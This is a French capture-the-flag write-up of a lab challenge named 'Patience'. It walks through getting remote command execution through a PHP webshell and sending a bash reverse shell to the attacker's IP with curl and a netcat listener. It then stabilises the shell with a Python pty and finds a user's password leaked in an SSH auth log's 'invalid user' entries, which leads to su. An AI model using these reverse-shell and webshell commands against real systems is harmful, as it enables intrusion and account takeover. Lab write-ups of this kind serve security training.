# Challenge « Patience » (Hard)

## Résumé

| | |
|---|---|
| **Nom** | Patience |
| **Difficulté** | Hard |
| **Hôte** | `sesame_street` — `10.10.0.8` |
| **Machine attaquante** | `10.8.0.241` |
| **Foothold** | Webshell PHP (`/sh.php`) → exécution de commande → reverse shell (`www-data`) |
| **Escalade** | Analyse d'un log SSH (`cookie_analysis`) → mot de passe fuité dans le champ `invalid user` → `su cookie-monster` |
| **Flag** | `EPI{********}` |

**Chaîne d'attaque :** RCE via webshell `sh.php` → reverse shell `www-data` → analyse du log d'authentification SSH → récupération du mot de passe de `cookie-monster` → `su` → `user.txt`.

---

## 1. Accès initial — Webshell RCE (`www-data`)

L'application héberge un webshell `sh.php` qui exécute la commande passée dans le paramètre POST `c`.
On l'utilise pour déclencher un **reverse shell** vers la machine attaquante.

Côté attaquant, on met un listener en écoute :

```bash
nc -lvnp 4444
```

Puis on déclenche le reverse shell via le webshell :

```bash
curl -s "http://10.10.0.8/sh.php" \
     --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/10.8.0.241/4444 0>&1'"
```

Réception de la connexion :

```
listening on [any] 4444 ...
connect to [10.8.0.241] from (UNKNOWN) [10.8.0.1] 34164
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@sesame_street:/var/www/html$
```

On obtient un shell en tant que **`www-data`** sur l'hôte `sesame_street`.

---

## 2. Stabilisation du shell (TTY)

Le shell brut n'a pas de job control. On le stabilise avec un pseudo-terminal Python :

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Cette étape est **nécessaire** : sans TTY, `su` refuse de lire le mot de passe
(`su: must be run from a terminal`).

---

## 3. Escalade de privilèges — Analyse du log SSH

Dans le home de `cookie-monster` se trouve un fichier de log d'authentification SSH :
`/home/cookie-monster/cookie_analysis`. C'est le cœur du challenge (« Patience » = fouiller
patiemment les logs).

```bash
F=/home/cookie-monster/cookie_analysis
```

### Recherche des connexions réussies (aucune exploitable)

```bash
grep -iE "Accepted (password|publickey)" $F
# → rien d'utile
```

### Astuce clé : chercher les `invalid user` rares

Quand un utilisateur tape par erreur son **mot de passe collé à son login** (ou se trompe de
champ), SSH enregistre le tout dans le champ « username » d'une ligne `invalid user`. On trie
par rareté : l'anomalie (l'humain distrait) apparaît peu de fois, contrairement au bruit des
bots (`root`, etc.).

```bash
# "invalid user" triés par rareté
grep -oP "invalid user \K\S+" $F | sort | uniq -c | sort -n | head
```

Résultat :

```
      2 cookie-monsterGiv3_Me_M04r_Co0Ki3s
```

À comparer avec le bruit de fond des bots (champ `user=`) :

```bash
grep -oP "user=\K\S+" $F | sort | uniq -c | sort -n | head
#   128 root
```

**Interprétation :** l'entrée `cookie-monsterGiv3_Me_M04r_Co0Ki3s` = login `cookie-monster`
collé à son mot de passe `Giv3_Me_M04r_Co0Ki3s`. Le mot de passe a la forme classique
(majuscule + chiffres), ce qu'on peut d'ailleurs isoler automatiquement :

```bash
grep -oP "(invalid user |user=)\K\S+" $F | grep -E "[A-Z]" | grep -E "[0-9]" | sort -u
```

- **Utilisateur :** `cookie-monster`
- **Mot de passe :** `Giv3_Me_M04r_Co0Ki3s`

---

## 4. Bascule vers `cookie-monster` et récupération du flag

```bash
su cookie-monster
# Password: Giv3_Me_M04r_Co0Ki3s

cookie-monster@sesame_street:/var/www/html$ cat /home/cookie-monster/user.txt
EPI{********}
```

> ⚠️ Sans le pseudo-TTY de l'étape 2, `su` échoue. C'est pourquoi le premier essai
> (`su cookie-monster` dans le shell brut) n'aboutissait pas.

**Flag :** `EPI{********}`

---

## 5. Leçons / points clés

- **Le webshell `sh.php`** donne une RCE directe : `--data-urlencode` évite les problèmes
  d'échappement du payload reverse shell.
- **Toujours upgrader le TTY** (`python3 -c 'import pty; pty.spawn("/bin/bash")'`) avant
  d'utiliser `su`/`sudo`.
- **Escalade par log** : les fichiers d'authentification SSH contiennent souvent des secrets.
  Le pattern gagnant est de chercher les `invalid user` **rares** — un mot de passe tapé dans
  le mauvais champ y apparaît en clair. Trier par fréquence croissante isole l'erreur humaine
  du bruit des scans automatisés.
- Thème « Sesame Street / Cookie Monster » : `Giv3_Me_M04r_Co0Ki3s` (« give me more cookies »),
  flag `0m_n0M_N0m...` (le bruit de mastication du Cookie Monster).
